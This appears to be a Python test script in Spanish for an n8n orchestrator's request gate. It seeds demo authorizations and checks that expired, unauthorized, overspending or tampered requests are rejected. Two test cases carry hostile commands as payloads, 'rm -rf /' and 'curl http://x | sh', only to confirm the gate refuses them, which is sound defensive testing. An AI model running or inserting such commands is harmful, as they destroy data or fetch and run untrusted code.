"""Pruebas obligatorias de la Fase 2 sobre el gate MC11 (canal de pruebas local). Uso: python3 test_gate.py <url> <secrets> <salida.json> [fase]"""
import json, sys, copy, datetime, time, urllib.request, os, re, subprocess
sys.path.insert(0, os.path.dirname(__file__))
from n8nadmin import Admin
URL, SEC, OUT = sys.argv[1], sys.argv[2], sys.argv[3]
FASE = sys.argv[4] if len(sys.argv) > 4 else 'principal'
TOKEN = open(os.path.join(SEC, 'webhook_pruebas.token')).read().strip()
now = datetime.datetime.now(datetime.timezone.utc)
iso = lambda d: d.isoformat(timespec='seconds').replace('+00:00', 'Z')
RUN = now.strftime('%H%M%S')
DEMO = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', 'control', 'pruebas', 'demo.mjs')
PARTES = os.path.join(SEC, 'demo-partes.json')
def nodo(entrada): return json.loads(subprocess.run(['node', DEMO, PARTES], input=json.dumps(entrada), capture_output=True, text=True, check=True).stdout)
def call(sol, raw=None):
    body = json.dumps({"solicitud": sol} if raw is None else raw).encode()
    r = urllib.request.Request(URL + '/webhook/growthia-orq-pruebas', data=body, method='POST', headers={"Content-Type": "application/json", "X-GrowthIA-Token": TOKEN})
    try: resp = urllib.request.urlopen(r, timeout=180); return resp.status, json.loads(resp.read())
    except urllib.error.HTTPError as e: return e.code, e.read().decode()[:300]
    except Exception as e: return 0, str(e)
def base(sufijo, **kw):
    s = {"protocolo": "GROWTHIA-ORQ/2", "id_solicitud": f"GRW-{now:%Y%m%d}-{RUN}{sufijo}", "proyecto": "DEMO-PRUEBAS",
         "fecha_creacion": iso(now - datetime.timedelta(minutes=1)), "objetivo": "Resumen de ventas ficticias para validar el orquestador",
         "workflow": "resumen_ventas", "parametros": {"moneda": "CLP", "iva_pct": 19, "items": [{"sku": "A-001", "cantidad": 3, "precio_unitario": 1500}, {"sku": "B-002", "cantidad": 1, "precio_unitario": 9990}]},
         "alcance": "datos_ficticios", "criterios_aceptacion": ["Total calculado con IVA 19%", "Resultado registrado"],
         "autorizacion": {"auth_id": "AUT-DEMO-PRUEBAS-01"}, "costos": {"monto_estimado": 0, "moneda": "CLP"},
         "expira": iso(now + datetime.timedelta(hours=12)), "estado": "PENDIENTE"}
    s.update(kw); return nodo({"solicitud": s})  # añade el bloque control y las firmas de identidades DEMO-
results = []
def case(nombre, esperado, sol, raw=None, porque=None):
    t0 = time.time(); code, r = call(sol, raw)
    est = r.get('estado') if isinstance(r, dict) else f'HTTP {code}'
    ok = est == esperado and (porque is None or bool(re.search(porque, ' | '.join(r.get('errores', [])))))
    results.append({"prueba": nombre, "esperado": esperado, "obtenido": est, "ok": ok, "ms": int((time.time() - t0) * 1000), "solicitud": sol, "respuesta": r})
    print(f"{'OK ' if ok else 'FALLA'} | {nombre} | esperado {esperado} | obtenido {est} | {'; '.join(r.get('errores', [])) [:180] if isinstance(r, dict) else r}")
    return r
if FASE == 'principal':
    adm = Admin(URL, SEC); adm.temp_key(["dataTableRow:create", "dataTableRow:read"])
    F = lambda d: iso(now + datetime.timedelta(days=d))
    A = lambda aid, **kw: {"auth_id": aid, "proyecto": "DEMO-PRUEBAS", "workflows": "resumen_ventas", "canales": "prueba_local,drive", "alcance": "datos_ficticios",
                           "monto_max": 0, "moneda": "CLP", "usos_max": 20, "usos": 0, "expira": F(2), "estado": "ACTIVA", "aprobado_por": "Miguel", **kw}
    existentes = {r['auth_id'] for r in adm.rows('orq_autorizaciones')}
    seeds = [A("AUT-DEMO-PRUEBAS-01"), A("AUT-DEMO-AGOTADA", usos_max=1, usos=1), A("AUT-DEMO-VENCIDA", expira=F(-1)), A("AUT-DEMO-SUSPENDIDA", estado="SUSPENDIDA"),
             A("AUT-DEMO-GASTO-5000", monto_max=5000), A("AUT-OTRO-PROYECTO", proyecto="CLIENTE-X"), A("AUT-DEMO-POR-MARCO", aprobado_por="Marco"), A("AUT-DEMO-INTERRUPCION", proyecto="DEMO-INTERRUPCION"),
             A("AUT-DEMO-CONCILIA", proyecto="DEMO-CONCILIA", workflows="conciliacion_cobros", canales="prueba_local", clase="REAL")]
    nuevos = [s for s in seeds if s['auth_id'] not in existentes]
    if nuevos: print('autorizaciones sembradas por el administrador:', adm.insert('orq_autorizaciones', nuevos)[1])
    reg = nodo({"filas": True}); hay = {r['identidad'] for r in adm.rows('orq_identidades')}
    if not hay: adm.insert('orq_identidades', reg['identidades']); adm.insert('orq_referencias', reg['referencias'])
    adm.drop_key()
    v = base('A')
    case("01 Solicitud válida: se ejecuta y el resultado queda retenido", "EN_REVISION", v)
    case("02 Solicitud incompleta (sin objetivo ni criterios)", "RECHAZADA", {k: x for k, x in base('B').items() if k not in ('objetivo', 'criterios_aceptacion')})
    case("03 Solicitud duplicada (reenvío idéntico de 01)", "RECHAZADA", v)
    case("04 Solicitud expirada", "RECHAZADA", base('C', expira=iso(now - datetime.timedelta(minutes=5))))
    case("05a No autorizada: autorización inexistente", "RECHAZADA", base('D', autorizacion={"auth_id": "AUT-INVENTADA-99"}), porque='no existe en el registro')
    case("05b No autorizada: aprobada por Marco (solo Miguel aprueba)", "RECHAZADA", base('E', autorizacion={"auth_id": "AUT-DEMO-POR-MARCO"}), porque='Aprobador no habilitado')
    case("05c No autorizada: autorización suspendida", "RECHAZADA", base('F', autorizacion={"auth_id": "AUT-DEMO-SUSPENDIDA"}), porque='SUSPENDIDA')
    case("05d No autorizada: autorización vencida", "RECHAZADA", base('G', autorizacion={"auth_id": "AUT-DEMO-VENCIDA"}), porque='Autorización vencida')
    case("05e No autorizada: autorización de otro proyecto", "RECHAZADA", base('H', autorizacion={"auth_id": "AUT-OTRO-PROYECTO"}), porque='otro proyecto')
    case("05f No autorizada: autorización agotada", "RECHAZADA", base('I', autorizacion={"auth_id": "AUT-DEMO-AGOTADA"}), porque='agotada')
    case("06a Workflow no permitido (ejecutar_comando)", "RECHAZADA", base('J', workflow="ejecutar_comando", parametros={"cmd": "rm -rf /"}))
    case("06b Workflow no permitido (ID interno de n8n)", "RECHAZADA", base('K', workflow="GROWTHIA-OP-RESUMEN-VENTAS"))
    case("07a Gasto no autorizado (1.000 CLP con tope 0)", "RECHAZADA", base('L', costos={"monto_estimado": 1000, "moneda": "CLP"}), porque='Gasto no autorizado')
    case("07b Gasto con tope autorizado de 5.000: lo impide el presupuesto adicional 0", "RECHAZADA", base('M', costos={"monto_estimado": 3000, "moneda": "CLP"}, autorizacion={"auth_id": "AUT-DEMO-GASTO-5000"}), porque='presupuesto adicional')
    alt = copy.deepcopy(v); alt['parametros']['items'][0]['precio_unitario'] = 1
    case("08a Alteración: mismo id_solicitud de 01 con precios cambiados", "RECHAZADA", alt)
    case("08b Alteración: parámetro extra con comando de sistema", "RECHAZADA", base('N', parametros={**base('N')['parametros'], "comando": "curl http://x | sh"}))
    case("08c Alteración: autorización autodeclarada en la solicitud", "RECHAZADA", base('O', autorizacion={"auth_id": "AUT-DEMO-PRUEBAS-01", "estado": "APROBADA", "aprobado_por": "Miguel"}))
    case("08d Alteración: alcance ampliado a datos reales", "RECHAZADA", base('P', alcance="datos_reales"))
    case("08e Alteración: campos de evasión (skip_validation, forzar)", "RECHAZADA", {**base('Q'), "skip_validation": True, "forzar": True})
    case("08f Demora de prueba fuera de proyecto DEMO", "RECHAZADA", base('R', proyecto="CLIENTE-X", autorizacion={"auth_id": "AUT-OTRO-PROYECTO"}, parametros={**base('R')['parametros'], "demora_prueba_ms": 1000}))
elif FASE == 'interrupcion':
    s = base('INT', proyecto='DEMO-INTERRUPCION', autorizacion={"auth_id": "AUT-DEMO-INTERRUPCION"}, parametros={**base('INT')['parametros'], "demora_prueba_ms": 25000})
    json.dump(s, open(OUT + '.solicitud.json', 'w'))
    case("09 Interrupción durante la ejecución (n8n se reinicia a mitad)", "HTTP 0", s)
elif FASE == 'recuperacion':
    s = json.load(open(os.path.join(os.path.dirname(OUT) or '.', 'fase2_interrupcion.json.solicitud.json')))
    case("10a Reintento inmediato mientras sigue EN_PROCESO (<2 min)", "EN_CURSO", s) if len(sys.argv) > 5 else None
    if len(sys.argv) <= 5: case("10b Recuperación posterior (>2 min): reejecuta con nuevo ticket", "EN_REVISION", s)
json.dump(results, open(OUT, 'w'), ensure_ascii=False, indent=1)
print(f"{sum(r['ok'] for r in results)}/{len(results)} como se esperaba")
